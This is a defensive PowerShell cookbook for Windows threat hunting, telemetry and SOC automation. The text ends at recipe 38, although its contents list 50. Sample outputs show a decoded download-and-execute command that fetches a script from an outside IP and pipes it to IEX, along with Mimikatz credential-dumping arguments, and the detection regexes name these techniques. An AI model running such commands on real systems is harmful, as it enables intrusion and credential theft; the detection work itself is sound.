# PowerShell Telemetry, Detection & Automation

50 PowerShell recipes for collecting telemetry, hunting threats, and automating SOC tasks on Windows. Each one runs in PowerShell 5.1 or 7 unless otherwise noted. Each has a sample log shape, the command, sample output, and a tuning note.

Sections:

- **Telemetry** (1–20) — read EVTX, CSV, JSON, IIS, registry, WMI, Event Tracing for Windows, scheduled tasks, services.
- **Detection** (21–35) — LSASS handle access, suspicious PowerShell, password spray, lateral SMB, new admin accounts, persistence triplets.
- **Automation** (36–50) — alerting, ship to SIEM, schedule tasks, isolate hosts, generate reports.

---

## Table of contents

| # | Recipe |
|---|---|
| 1 | [Read a JSON-lines log file](#1-read-a-json-lines-log-file) |
| 2 | [Stream a multi-GB file](#2-stream-a-multi-gb-file) |
| 3 | [Parse CSV with Import-Csv](#3-parse-csv-with-import-csv) |
| 4 | [Read a gzipped log file](#4-read-a-gzipped-log-file) |
| 5 | [Read Security EVTX events with Get-WinEvent](#5-read-security-evtx-events-with-get-winevent) |
| 6 | [Parse EVTX into structured objects via XPath](#6-parse-evtx-into-structured-objects-via-xpath) |
| 7 | [Read an IIS W3C log](#7-read-an-iis-w3c-log) |
| 8 | [Tail a log file like tail -f](#8-tail-a-log-file-like-tail--f) |
| 9 | [Read Windows event log filtered by ID](#9-read-windows-event-log-filtered-by-id) |
| 10 | [Inventory installed software via registry](#10-inventory-installed-software-via-registry) |
| 11 | [Inventory running services + signatures](#11-inventory-running-services--signatures) |
| 12 | [Inventory scheduled tasks](#12-inventory-scheduled-tasks) |
| 13 | [Inventory firewall rules](#13-inventory-firewall-rules) |
| 14 | [Pull DNS client cache](#14-pull-dns-client-cache) |
| 15 | [Snapshot active TCP connections + owning process](#15-snapshot-active-tcp-connections--owning-process) |
| 16 | [Read PowerShell ScriptBlock events (4104)](#16-read-powershell-scriptblock-events-4104) |
| 17 | [Read Sysmon log filtered by EID](#17-read-sysmon-log-filtered-by-eid) |
| 18 | [Inventory local user accounts](#18-inventory-local-user-accounts) |
| 19 | [Get running processes with signature info](#19-get-running-processes-with-signature-info) |
| 20 | [Read CloudTrail JSON exported as flat files](#20-read-cloudtrail-json-exported-as-flat-files) |
| 21 | [Failed sign-in burst from one IP](#21-failed-sign-in-burst-from-one-ip) |
| 22 | [LSASS access (Sysmon EID 10) hunt](#22-lsass-access-sysmon-eid-10-hunt) |
| 23 | [Decode -EncodedCommand payloads](#23-decode--encodedcommand-payloads) |
| 24 | [Find DownloadString / IEX patterns](#24-find-downloadstring--iex-patterns) |
| 25 | [WMI persistence creation triplet](#25-wmi-persistence-creation-triplet) |
| 26 | [Registry Run-key modifications](#26-registry-run-key-modifications) |
| 27 | [Off-hours admin sign-ins](#27-off-hours-admin-sign-ins) |
| 28 | [New local admin (4720 + 4732 join)](#28-new-local-admin-4720--4732-join) |
| 29 | [Mimikatz strings in command line](#29-mimikatz-strings-in-command-line) |
| 30 | [Unsigned binaries in user-writable paths](#30-unsigned-binaries-in-user-writable-paths) |
| 31 | [Lateral SMB by user + host pair](#31-lateral-smb-by-user--host-pair) |
| 32 | [Rare process executions across hosts](#32-rare-process-executions-across-hosts) |
| 33 | [Suspicious PowerShell parent (Word, Outlook)](#33-suspicious-powershell-parent-word-outlook) |
| 34 | [Hunt scheduled tasks created recently](#34-hunt-scheduled-tasks-created-recently) |
| 35 | [Find services with paths in writable directories](#35-find-services-with-paths-in-writable-directories) |
| 36 | [Send Slack alert via webhook](#36-send-slack-alert-via-webhook) |
| 37 | [Send email via Send-MailMessage replacement](#37-send-email-via-send-mailmessage-replacement) |
| 38 | [Ship event to Splunk HEC](#38-ship-event-to-splunk-hec) |
| 39 | [Ship event to Sentinel Data Collector](#39-ship-event-to-sentinel-data-collector) |
| 40 | [Bulk-write events to Elasticsearch](#40-bulk-write-events-to-elasticsearch) |
| 41 | [Isolate host (firewall lockdown)](#41-isolate-host-firewall-lockdown) |
| 42 | [Force AD password reset for compromised user](#42-force-ad-password-reset-for-compromised-user) |
| 43 | [Disable a Windows service](#43-disable-a-windows-service) |
| 44 | [Quarantine file via copy + delete](#44-quarantine-file-via-copy--delete) |
| 45 | [Daily summary HTML report](#45-daily-summary-html-report) |
| 46 | [Schedule a recurring detection script](#46-schedule-a-recurring-detection-script) |
| 47 | [Watch a directory for new files](#47-watch-a-directory-for-new-files) |
| 48 | [Pull recent Defender alerts via Graph API](#48-pull-recent-defender-alerts-via-graph-api) |
| 49 | [Backup Security log to evtx and clear](#49-backup-security-log-to-evtx-and-clear) |
| 50 | [Generate markdown report from alert JSON](#50-generate-markdown-report-from-alert-json) |

---

## Telemetry

### 1. Read a JSON-lines log file

```powershell
Get-Content auth.ndjson | ForEach-Object {
    $e = $_ | ConvertFrom-Json
    if ($e.event.outcome -eq "failure") { "$($e.user) $($e.source.ip)" }
}
```

**Sample input (`auth.ndjson`):**
```jsonl
{"user":"jdoe","source":{"ip":"10.0.4.27"},"event":{"outcome":"success"}}
{"user":"admin","source":{"ip":"185.220.101.34"},"event":{"outcome":"failure"}}
```

**Sample output:**
```
admin 185.220.101.34
```

**Tuning:** for big files, use `[System.IO.File]::ReadLines()` instead of `Get-Content` — it streams without pipeline overhead.

---

### 2. Stream a multi-GB file

```powershell
foreach ($line in [System.IO.File]::ReadLines("huge_access.log")) {
    if ($line -match '" 401 ') {
        $line
    }
}
```

**Run:** `.\stream.ps1` — handles >10 GB without memory pressure.

**Sample output:**
```
198.51.100.7 - - [23/May/2026:09:11:09 +0000] "GET /admin HTTP/1.1" 401 0 ...
```

**Tuning:** add a counter + `Write-Progress` to give feedback on long jobs.

---

### 3. Parse CSV with Import-Csv

```powershell
Import-Csv logins.csv | Where-Object outcome -eq "failure" |
    Select-Object timestamp, user, src_ip
```

**Sample input (`logins.csv`):**
```
timestamp,user,src_ip,outcome
2026-05-23T09:11:09Z,jdoe,10.0.4.27,success
2026-05-23T09:11:12Z,admin,185.220.101.34,failure
```

**Sample output:**
```
timestamp             user  src_ip
---------             ----  ------
2026-05-23T09:11:12Z  admin 185.220.101.34
```

**Tuning:** explicit `-Delimiter ";"` if the CSV uses semicolons (common in non-US locales). Pipe to `Format-Table -AutoSize` for nicer terminal output.

---

### 4. Read a gzipped log file

```powershell
$gz = [System.IO.Compression.GZipStream]::new(
    [System.IO.File]::OpenRead("auth.ndjson.gz"),
    [System.IO.Compression.CompressionMode]::Decompress
)
$reader = [System.IO.StreamReader]::new($gz)
while (-not $reader.EndOfStream) {
    $line = $reader.ReadLine()
    $e = $line | ConvertFrom-Json
    if ($e.event.outcome -eq "failure") { "$($e.user) $($e.source.ip)" }
}
$reader.Close()
```

**Sample output:**
```
admin 185.220.101.34
```

**Tuning:** wrap in `try`/`finally` to ensure `$reader.Close()` even on error. For nested archives, swap GZipStream for `[ZipArchive]`.

---

### 5. Read Security EVTX events with Get-WinEvent

```powershell
Get-WinEvent -FilterHashtable @{
    LogName  = "Security"
    Id       = 4625
    StartTime = (Get-Date).AddHours(-1)
} | Select-Object TimeCreated,
    @{n="TargetUser";e={$_.Properties[5].Value}},
    @{n="SourceIP";  e={$_.Properties[19].Value}}
```

**Sample output:**
```
TimeCreated         TargetUser SourceIP
-----------         ---------- --------
5/23/2026 9:11:09  admin       185.220.101.34
```

**Tuning:** `Get-WinEvent` is much faster than `Get-EventLog`. For very-high-volume hunts, use `Get-WinEvent -FilterXPath` with raw XPath for further speedup.

---

### 6. Parse EVTX into structured objects via XPath

```powershell
Get-WinEvent -Path C:\Logs\Security.evtx -FilterXPath "*[System[EventID=4625]]" |
    ForEach-Object {
        $xml = [xml]$_.ToXml()
        $data = @{}
        $xml.Event.EventData.Data | ForEach-Object { $data[$_.Name] = $_.'#text' }
        [pscustomobject]@{
            Time     = $_.TimeCreated
            User     = $data["TargetUserName"]
            SourceIP = $data["IpAddress"]
            LogonType= $data["LogonType"]
        }
    }
```

**Sample output:**
```
Time                User   SourceIP        LogonType
----                ----   --------        ---------
5/23/2026 9:11:09  admin   185.220.101.34  3
```

**Tuning:** caching the Data->name lookup in a hashtable is much faster than re-walking the XML for each property.

---

### 7. Read an IIS W3C log

```powershell
$lines = Get-Content C:\inetpub\logs\LogFiles\W3SVC1\u_ex260523.log
$fieldsLine = $lines | Where-Object { $_ -like "#Fields:*" } | Select-Object -Last 1
$fields = $fieldsLine -replace "^#Fields: " -split " "

$lines | Where-Object { $_ -notlike "#*" } | ForEach-Object {
    $values = $_ -split " "
    $obj = [pscustomobject]@{}
    for ($i = 0; $i -lt $fields.Count; $i++) {
        $obj | Add-Member -NotePropertyName $fields[$i] -NotePropertyValue $values[$i]
    }
    if ($obj.'sc-status' -eq "401") { $obj }
}
```

**Sample input lines:**
```
#Fields: date time c-ip cs-method cs-uri-stem sc-status
2026-05-23 09:11:09 198.51.100.7 GET /admin 401
```

**Sample output:** structured PSCustomObject with all fields, filtered to 401s.

**Tuning:** the field list can change mid-file (when the IIS site config changes). Always re-parse the last `#Fields:` line before splitting.

---

### 8. Tail a log file like `tail -f`

```powershell
Get-Content -Path "C:\Logs\app.log" -Wait -Tail 0 | ForEach-Object {
    if ($_ -match "ERROR") { Write-Host $_ -ForegroundColor Red }
}
```

**Sample output:** new lines appear; `ERROR` lines highlighted red.

**Tuning:** `-Wait` blocks until the file gets a new line; combine with `Start-Job` to monitor multiple files in parallel.

---

### 9. Read Windows event log filtered by ID

```powershell
Get-WinEvent -FilterHashtable @{LogName="System"; Id=7045} -MaxEvents 50 |
    Select-Object TimeCreated, Message
```

EID 7045 = a service was installed — a common persistence indicator.

**Sample output:**
```
TimeCreated         Message
-----------         -------
5/23/2026 9:11:09  A service was installed in the system. Service Name: SystemUpdate ...
```

**Tuning:** for a hunt across multiple hosts: `Invoke-Command -ComputerName $hosts { Get-WinEvent ... }`.

---

### 10. Inventory installed software via registry

```powershell
$paths = @(
    "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*",
    "HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*"
)
Get-ItemProperty $paths -ErrorAction SilentlyContinue |
    Where-Object DisplayName |
    Select-Object DisplayName, DisplayVersion, Publisher, InstallDate
```

**Sample output:**
```
DisplayName             DisplayVersion Publisher        InstallDate
-----------             -------------- ---------        -----------
Google Chrome           120.0.6099.110 Google LLC       20260301
```

**Tuning:** add `-and $_.UninstallString` to drop entries without an uninstall command — usually marker subkeys, not real installs.

---

### 11. Inventory running services + signatures

```powershell
Get-CimInstance Win32_Service | ForEach-Object {
    $svc = $_
    $signed = $null
    if ($svc.PathName) {
        $exe = $svc.PathName -replace '^"([^"]+)".*', '$1'
        if (Test-Path $exe) {
            $signed = (Get-AuthenticodeSignature $exe).Status
        }
    }
    [pscustomobject]@{
        Name = $svc.Name
        State = $svc.State
        StartMode = $svc.StartMode
        PathName = $svc.PathName
        Signed = $signed
    }
} | Where-Object { $_.Signed -ne "Valid" -and $_.State -eq "Running" }
```

**Sample output:**
```
Name        State   StartMode Signed
----        -----   --------- ------
UpdaterSvc  Running Auto      NotSigned
```

**Tuning:** add filtering by `StartMode -eq "Auto"` to focus on persistence-class services.

---

### 12. Inventory scheduled tasks

```powershell
Get-ScheduledTask | ForEach-Object {
    $info = Get-ScheduledTaskInfo $_.TaskName
    [pscustomobject]@{
        Name = $_.TaskName
        Path = $_.TaskPath
        State = $_.State
        Author = $_.Principal.UserId
        LastRun = $info.LastRunTime
        Action = ($_.Actions | ForEach-Object Execute) -join "; "
    }
} | Where-Object { $_.Action -match "powershell|cmd|cscript|wscript" }
```

**Sample output:**
```
Name         Path        State   Author        LastRun           Action
----         ----        -----   ------        -------           ------
WeirdTask    \Custom\    Ready   CORP\jdoe    5/23/2026 09:11   powershell.exe -enc ...
```

**Tuning:** add `-and $_.Author -notlike "SYSTEM*"` to focus on user-created tasks (more suspicious).

---

### 13. Inventory firewall rules

```powershell
Get-NetFirewallRule | Where-Object { $_.Enabled -eq "True" } | ForEach-Object {
    $f = $_ | Get-NetFirewallApplicationFilter -ErrorAction SilentlyContinue
    [pscustomobject]@{
        Name = $_.DisplayName
        Action = $_.Action
        Direction = $_.Direction
        Program = $f.Program
    }
} | Where-Object { $_.Direction -eq "Inbound" -and $_.Action -eq "Allow" }
```

**Sample output:**
```
Name              Action Direction Program
----              ------ --------- -------
Custom Inbound    Allow  Inbound   C:\Users\public\downloads\update.exe
```

**Tuning:** an inbound Allow for a binary in `%public%` is suspicious — write that as its own one-liner alert.

---

### 14. Pull DNS client cache

```powershell
Get-DnsClientCache | Select-Object Entry, Data, TimeToLive |
    Sort-Object TimeToLive -Descending |
    Select-Object -First 20
```

**Sample output:**
```
Entry              Data            TimeToLive
-----              ----            ----------
tun.attacker.net   93.184.216.34   8 (low TTL — likely tunnel)
```

**Tuning:** combine with high-entropy detection (see #24 in the Python cookbook) on the Entry column to find DGA/tunnel queries.

---

### 15. Snapshot active TCP connections + owning process

```powershell
Get-NetTCPConnection -State Established | ForEach-Object {
    $p = Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue
    [pscustomobject]@{
        Local = "$($_.LocalAddress):$($_.LocalPort)"
        Remote = "$($_.RemoteAddress):$($_.RemotePort)"
        Process = $p.ProcessName
        Path = $p.Path
        Pid = $_.OwningProcess
    }
} | Where-Object { $_.Process -notin "svchost","System","msedge","chrome","firefox" }
```

**Sample output:**
```
Local            Remote                  Process     Path                                Pid
-----            ------                  -------     ----                                ---
10.0.4.27:54123  93.184.216.34:443       update      C:\Users\public\downloads\update.exe 7124
```

**Tuning:** `Get-NetTCPConnection` is slow on busy hosts (lots of svchost connections); pre-filter with `-RemotePort 443 -RemoteAddress (-notlike "10.*")` for outbound-to-internet only.

---

### 16. Read PowerShell ScriptBlock events (4104)

```powershell
Get-WinEvent -FilterHashtable @{
    LogName="Microsoft-Windows-PowerShell/Operational"; Id=4104
    StartTime=(Get-Date).AddHours(-24)
} | Where-Object { $_.Properties[2].Value -match "(IEX|DownloadString|FromBase64String)" } |
    ForEach-Object {
        [pscustomobject]@{
            Time = $_.TimeCreated
            User = $_.UserId
            Block = ($_.Properties[2].Value -replace "\s+", " " | ForEach-Object Substring 0 200)
        }
    }
```

**Sample output:**
```
Time                User                          Block
----                ----                          -----
5/23/2026 09:11:09  S-1-5-21-...                  $s = New-Object Net.WebClient; $s.DownloadString(...
```

**Tuning:** ScriptBlock logs need to be enabled (`Set-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging -Name EnableScriptBlockLogging -Value 1`). Without it this query returns empty.

---

### 17. Read Sysmon log filtered by EID

```powershell
Get-WinEvent -FilterHashtable @{
    LogName = "Microsoft-Windows-Sysmon/Operational"
    Id = 1
    StartTime = (Get-Date).AddMinutes(-30)
} | Where-Object { $_.Properties[4].Value -like "*powershell.exe" } |
    Select-Object TimeCreated, @{n="Image";e={$_.Properties[4].Value}}, @{n="Cmd";e={$_.Properties[10].Value}}
```

**Sample output:**
```
TimeCreated         Image                   Cmd
-----------         -----                   ---
5/23/2026 09:11:09  C:\Windows\...\powershell.exe  -nop -w hidden -enc ...
```

**Tuning:** to get all field names: `$_.Properties[i] for i in $((0..($_.Properties.Count-1)))` — Sysmon's data layout differs per event ID.

---

### 18. Inventory local user accounts

```powershell
Get-LocalUser | Select-Object Name, Enabled, LastLogon, PasswordLastSet, Description |
    Where-Object { $_.Enabled -and $_.Name -ne (whoami).Split("\")[-1] }
```

**Sample output:**
```
Name        Enabled LastLogon          PasswordLastSet    Description
----        ------- ---------          ---------------    -----------
aetest_4823 True    5/23/2026 09:11   5/23/2026 09:11   Adversary emulation test
```

**Tuning:** add `Get-LocalGroupMember Administrators` and join to identify which local users are privileged.

---

### 19. Get running processes with signature info

```powershell
Get-Process | Where-Object Path | ForEach-Object {
    $sig = Get-AuthenticodeSignature $_.Path
    [pscustomobject]@{
        Name = $_.ProcessName
        Pid = $_.Id
        Path = $_.Path
        Signed = $sig.Status
        Signer = $sig.SignerCertificate.Subject
    }
} | Where-Object { $_.Signed -ne "Valid" }
```

**Sample output:**
```
Name    Pid    Path                                    Signed     Signer
----    ---    ----                                    ------     ------
update  7124   C:\Users\public\downloads\update.exe   NotSigned  -
```

**Tuning:** unsigned binaries running with `IntegrityLevel: High` (admin context) are far more suspicious. Cross-reference with `Get-Process | Select Id, IntegrityLevel`.

---

### 20. Read CloudTrail JSON exported as flat files

```powershell
Get-ChildItem cloudtrail\ -Recurse -Filter "*.json.gz" | ForEach-Object {
    $gz = [System.IO.Compression.GZipStream]::new(
        [System.IO.File]::OpenRead($_.FullName),
        [System.IO.Compression.CompressionMode]::Decompress)
    $sr = [System.IO.StreamReader]::new($gz)
    $body = $sr.ReadToEnd() | ConvertFrom-Json
    $sr.Close()
    $body.Records | Where-Object eventName -eq "ConsoleLogin" |
        Where-Object errorMessage |
        Select-Object eventTime, @{n="user";e={$_.userIdentity.arn}}, errorMessage
}
```

**Sample output:**
```
eventTime           user                       errorMessage
---------           ----                       ------------
2026-05-23T09:11:09Z arn:aws:iam::123:user/jdoe Failed authentication
```

**Tuning:** if you'd rather use the AWS SDK directly, install `AWS.Tools.CloudTrail` and use `Get-CTEvent`.

---

## Detection

### 21. Failed sign-in burst from one IP

```powershell
$failed = Get-WinEvent -FilterHashtable @{LogName="Security";Id=4625;StartTime=(Get-Date).AddHours(-1)}
$failed | ForEach-Object {
    [pscustomobject]@{
        Time = $_.TimeCreated
        User = $_.Properties[5].Value
        IP   = $_.Properties[19].Value
    }
} | Group-Object IP | Where-Object Count -gt 10 |
    Select-Object Name, Count, @{n="Users";e={($_.Group.User | Select-Object -Unique) -join ", "}}
```

**Sample output:**
```
Name             Count Users
----             ----- -----
185.220.101.34   47    admin, root, sql_svc, jdoe, ...
```

**Tuning:** add `Where-Object Users.Length -gt 5` to require spread across multiple accounts (= spray, not single-user retry).

---

### 22. LSASS access (Sysmon EID 10) hunt

```powershell
Get-WinEvent -FilterHashtable @{LogName="Microsoft-Windows-Sysmon/Operational"; Id=10} |
    Where-Object {
        $_.Properties[5].Value -like "*\lsass.exe" -and
        $_.Properties[8].Value -in "0x1410","0x1010","0x1438","0x143a"
    } | Where-Object {
        $src = $_.Properties[3].Value
        $src -notmatch "(MsMpEng|MsSense|WmiPrvSE|CSFalconService)\.exe$"
    } | ForEach-Object {
        [pscustomobject]@{
            Time   = $_.TimeCreated
            Source = $_.Properties[3].Value
            Mask   = $_.Properties[8].Value
        }
    }
```

**Sample output:**
```
Time                Source                                   Mask
----                ------                                   ----
5/23/2026 09:11:09  C:\Users\public\downloads\update.exe    0x1410
```

**Tuning:** index `$_.Properties` is fragile — use the `Get-WinEvent ... -XPath` approach to filter inside the EVTX engine for big logs.

---

### 23. Decode -EncodedCommand payloads

```powershell
Get-WinEvent -FilterHashtable @{LogName="Microsoft-Windows-Sysmon/Operational";Id=1} |
    Where-Object { $_.Properties[10].Value -match "-(?:enc|encodedcommand|e|ec)\s+([A-Za-z0-9+/=]{16,})" } |
    ForEach-Object {
        $cmd = $_.Properties[10].Value
        if ($cmd -match "-(?:enc|encodedcommand|e|ec)\s+([A-Za-z0-9+/=]+)") {
            $b64 = $Matches[1]
            $decoded = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b64))
            [pscustomobject]@{
                Time    = $_.TimeCreated
                Decoded = ($decoded -replace "\s+"," ").Substring(0,[Math]::Min(200,$decoded.Length))
            }
        }
    }
```

**Sample output:**
```
Time                Decoded
----                -------
5/23/2026 09:11:09  $s = New-Object Net.WebClient; $s.DownloadString('http://93.184.216.34/a.ps1') | IEX
```

**Tuning:** wrap the base64 decode in `try`/`catch` — partially-encoded blobs throw.

---

### 24. Find DownloadString / IEX patterns

```powershell
Get-WinEvent -FilterHashtable @{LogName="Microsoft-Windows-PowerShell/Operational"; Id=4104; StartTime=(Get-Date).AddDays(-1)} |
    Where-Object { $_.Properties[2].Value -match "(IEX|Invoke-Expression|DownloadString|DownloadFile|FromBase64String|Reflection\.Assembly\]::Load)" } |
    ForEach-Object {
        [pscustomobject]@{
            Time = $_.TimeCreated
            Host = $env:COMPUTERNAME
            Excerpt = $_.Properties[2].Value.Substring(0, [Math]::Min(160, $_.Properties[2].Value.Length))
        }
    }
```

**Sample output:**
```
Time                Host         Excerpt
----                ----         -------
5/23/2026 09:11:09  WIN10-LAB-02 $s = New-Object Net.WebClient; ...
```

**Tuning:** require two distinct indicators in one block via repeated `-match` — `DownloadString` alone is sometimes legit; `DownloadString + IEX + FromBase64String` is not.

---

### 25. WMI persistence creation triplet

```powershell
$wmi = Get-WmiObject -Namespace root\subscription -Class __EventFilter
$cons = Get-WmiObject -Namespace root\subscription -Class __EventConsumer
$bind = Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding

[pscustomobject]@{
    Filters = $wmi.Name
    Consumers = $cons.Name
    Bindings = $bind.Filter -join ", "
}
```

**Sample output:** lists all WMI subscription objects. Anything not from SCCM / Defender / your known-good list is suspicious.

**Tuning:** maintain a baseline `expected_wmi_objects.csv` and diff against current state.

---

### 26. Registry Run-key modifications

```powershell
$keys = @(
    "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run",
    "HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce",
    "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run",
    "HKLM:\Software\Microsoft\Windows\CurrentVersion\RunOnce"
)
foreach ($k in $keys) {
    Get-ItemProperty $k -ErrorAction SilentlyContinue |
        Select-Object -Property * -ExcludeProperty PS* |
        ForEach-Object {
            $_.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } |
                ForEach-Object { [pscustomobject]@{ Key=$k; Name=$_.Name; Value=$_.Value } }
        }
}
```

**Sample output:**
```
Key                                                      Name             Value
---                                                      ----             -----
HKCU:\Software\Microsoft\Windows\CurrentVersion\Run     WinUpdater       C:\Users\jdoe\AppData\Roaming\update.exe
```

**Tuning:** the noise filter is paths in `Program Files`, signed by Microsoft/Google/etc. Anything in `AppData\Roaming` or `\Users\Public\` is high-value.

---

### 27. Off-hours admin sign-ins

```powershell
$admins = (Get-LocalGroupMember Administrators).Name
Get-WinEvent -FilterHashtable @{LogName="Security";Id=4624;StartTime=(Get-Date).AddDays(-1)} |
    ForEach-Object {
        $user = $_.Properties[5].Value
        $logon = $_.Properties[8].Value
        [pscustomobject]@{
            Time = $_.TimeCreated
            User = "$($_.Properties[6].Value)\$user"
            LogonType = $logon
            IsAdmin = $_.Properties[6].Value+"\"+$user -in $admins
        }
    } | Where-Object {
        $_.IsAdmin -and $_.LogonType -in 2,10 -and
        ($_.Time.Hour -lt 7 -or $_.Time.Hour -gt 19)
    }
```

**Sample output:**
```
Time                User           LogonType IsAdmin
----                ----           --------- -------
5/23/2026 03:11:09  CORP\admin     10        True
```

**Tuning:** add weekend exclusion: `$_.Time.DayOfWeek -in "Saturday","Sunday"`.

---

### 28. New local admin (4720 + 4732 join)

```powershell
$created = Get-WinEvent -FilterHashtable @{LogName="Security";Id=4720;StartTime=(Get-Date).AddDays(-1)} |
    ForEach-Object {
        @{ User=$_.Properties[0].Value; Time=$_.TimeCreated }
    }
$added = Get-WinEvent -FilterHashtable @{LogName="Security";Id=4732;StartTime=(Get-Date).AddDays(-1)} |
    Where-Object { $_.Properties[1].Value -eq "S-1-5-32-544" }

foreach ($c in $created) {
    $match = $added | Where-Object { $_.Properties[0].Value -eq $c.User -and ($_.TimeCreated - $c.Time).TotalMinutes -lt 5 }
    if ($match) { "NEW ADMIN: $($c.User) at $($c.Time)" }
}
```

**Sample output:**
```
NEW ADMIN: aetest_4823 at 5/23/2026 9:11:02 AM
```

**Tuning:** add 4728 (domain global group) and the Domain Admins SID `*-512` for domain-side detection.

---

### 29. Mimikatz strings in command line

```powershell
Get-WinEvent -FilterHashtable @{LogName="Microsoft-Windows-Sysmon/Operational"; Id=1} |
    Where-Object { $_.Properties[10].Value -match "(sekurlsa::|lsadump::|kerberos::|privilege::debug)" } |
    Select-Object TimeCreated, @{n="User";e={$_.Properties[12].Value}}, @{n="Cmd";e={$_.Properties[10].Value}}
```

**Sample output:**
```
TimeCreated         User              Cmd
-----------         ----              ---
5/23/2026 9:11:09  CORP\contractor3   m1m.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
```

**Tuning:** match Sysmon EID 4104 (ScriptBlock) for in-memory Invoke-Mimikatz too — string is in the decoded block.

---

### 30. Unsigned binaries in user-writable paths

```powershell
$paths = @("C:\Users\*\AppData\Local\Temp\*.exe","C:\Users\Public\*.exe","C:\ProgramData\*.exe")
Get-ChildItem $paths -Recurse -ErrorAction SilentlyContinue | ForEach-Object {
    $sig = Get-AuthenticodeSignature $_.FullName
    if ($sig.Status -ne "Valid") {
        [pscustomobject]@{
            Path = $_.FullName
            Size = $_.Length
            Modified = $_.LastWriteTime
            Status = $sig.Status
        }
    }
}
```

**Sample output:**
```
Path                                       Size  Modified            Status
----                                       ----  --------            ------
C:\Users\public\downloads\update.exe       82432 5/23/2026 09:11:09 NotSigned
```

**Tuning:** combine with hash-uniqueness across fleet — singleton hashes + unsigned + writable path is a very tight signal.

---

### 31. Lateral SMB by user + host pair

```powershell
Get-WinEvent -FilterHashtable @{LogName="Security";Id=4624;StartTime=(Get-Date).AddDays(-1)} |
    Where-Object { $_.Properties[8].Value -eq 3 } |   # network logon
    ForEach-Object {
        [pscustomobject]@{
            User = $_.Properties[5].Value
            SrcIP = $_.Properties[18].Value
            Host = $env:COMPUTERNAME
        }
    } | Group-Object User | Where-Object Count -gt 5 |
    Select-Object Name, Count, @{n="Hosts";e={($_.Group.Host | Sort -Unique) -join ", "}}
```

**Sample output:**
```
Name      Count Hosts
----      ----- -----
admin     23    fileserver01, fileserver02, web01, ...
```

**Tuning:** to span the fleet, run on each host and aggregate via Splunk/Sentinel/EDR.

---

### 32. Rare process executions across hosts

```powershell
# Assumes you have a CSV exported from your EDR: image, host
$rows = Import-Csv proc_inventory.csv
$rows | Group-Object Image | Where-Object Count -eq 1 |
    Select-Object Name, @{n="Host";e={$_.Group.Host}}, Count
```

**Sample output:**
```
Name                                       Host           Count
----                                       ----           -----
C:\Users\public\downloads\update.exe       WEB-PROD-01    1
```

**Tuning:** for a true fleet-wide rare-process hunt, weight by total hosts in your environment — singleton in 100 hosts is interesting, singleton in 5 hosts is noise.

---

### 33. Suspicious PowerShell parent (Word, Outlook)

```powershell
Get-WinEvent -FilterHashtable @{LogName="Microsoft-Windows-Sysmon/Operational"; Id=1} |
    Where-Object {
        $_.Properties[4].Value -match "powershell\.exe$" -and
        $_.Properties[19].Value -match "(WINWORD|EXCEL|POWERPNT|OUTLOOK|Acrobat)\.EXE$"
    } | Select-Object TimeCreated,
        @{n="Parent";e={$_.Properties[19].Value}},
        @{n="Cmd";e={$_.Properties[10].Value}}
```

**Sample output:**
```
TimeCreated         Parent                                          Cmd
-----------         ------                                          ---
5/23/2026 09:11:09  C:\Program Files\...\WINWORD.EXE                powershell.exe -enc ...
```

**Tuning:** Word/Excel/PowerPoint parents launching PowerShell is the classic maldoc pattern. Treat every hit as a P0.

---

### 34. Hunt scheduled tasks created recently

```powershell
Get-WinEvent -FilterHashtable @{LogName="Security"; Id=4698; StartTime=(Get-Date).AddDays(-1)} |
    ForEach-Object {
        $xml = [xml]$_.ToXml()
        [pscustomobject]@{
            Time = $_.TimeCreated
            Creator = $_.Properties[1].Value
            TaskName = $_.Properties[5].Value
        }
    }
```

EID 4698 = scheduled task created.

**Sample output:**
```
Time                Creator                       TaskName
----                -------                       --------
5/23/2026 09:11:09  CORP\jdoe                    \Microsoft\Windows\UpdateOrchestrator\UpdateX
```

**Tuning:** filter on `Creator` not in your IT admin allowlist.

---

### 35. Find services with paths in writable directories

```powershell
Get-CimInstance Win32_Service | Where-Object PathName | ForEach-Object {
    $exe = $_.PathName -replace '^"([^"]+)".*', '$1'
    if ($exe -match "C:\\Users\\|C:\\ProgramData\\|C:\\Temp\\") {
        [pscustomobject]@{ Name=$_.Name; Path=$exe; State=$_.State }
    }
}
```

**Sample output:**
```
Name         Path                                       State
----         ----                                       -----
SusService   C:\Users\public\downloads\service.exe     Running
```

**Tuning:** combine with #11 (signature check) — unsigned service in a writable path is a strong persistence signal.

---

## Automation

### 36. Send Slack alert via webhook

```powershell
$webhook = $env:SLACK_WEBHOOK
$payload = @{ text = "*LSASS access detected*`n``host=WIN10-LAB-02 user=jdoe``" } | ConvertTo-Json
Invoke-RestMethod -Uri $webhook -Method Post -Body $payload -ContentType "application/json"
```

**Run:** `$env:SLACK_WEBHOOK="https://..."; .\slack.ps1`

**Sample output:** message in Slack.

**Tuning:** for blocks-API messages, build a more complex payload — see https://api.slack.com/block-kit.

---

### 37. Send email via Send-MailMessage replacement

```powershell
# Send-MailMessage is deprecated; use MailKit or the System.Net.Mail.SmtpClient
$smtp = [System.Net.Mail.SmtpClient]::new("smtp.yourdomain.com", 587)
$smtp.EnableSsl = $true
$smtp.Credentials = [System.Net.NetworkCredential]::new("soc@yourdomain.com", $env:SMTP_PASS)

$msg = [System.Net.Mail.MailMessage]::new(
    "soc@yourdomain.com", "you@yourdomain.com",
    "Daily SOC summary 2026-05-23",
    "12 alerts last 24h..."
)
$smtp.Send($msg)
```

**Sample output:** email sent.

**Tuning:** for HTML email use `$msg.IsBodyHtml = $true` and a templated body.

---

### 38. Ship event to Splunk HEC

```powershell
$url = $env:SPLUNK_HEC_URL
$token = $env:SPLUNK_HEC_TOKEN
$event = @{ event = @{ rule_id = "LSASS_001"; host = "WIN10-LAB-02" }; sourcetype = "ps_detector" } | ConvertTo-Json
Invoke-RestMethod -Uri $url -Method Post -Body $event -Headers @{ Authorization = "Splunk $token" } -ContentType "application/json"
```

**Sample output:** `{"text":"Success","code":0}`

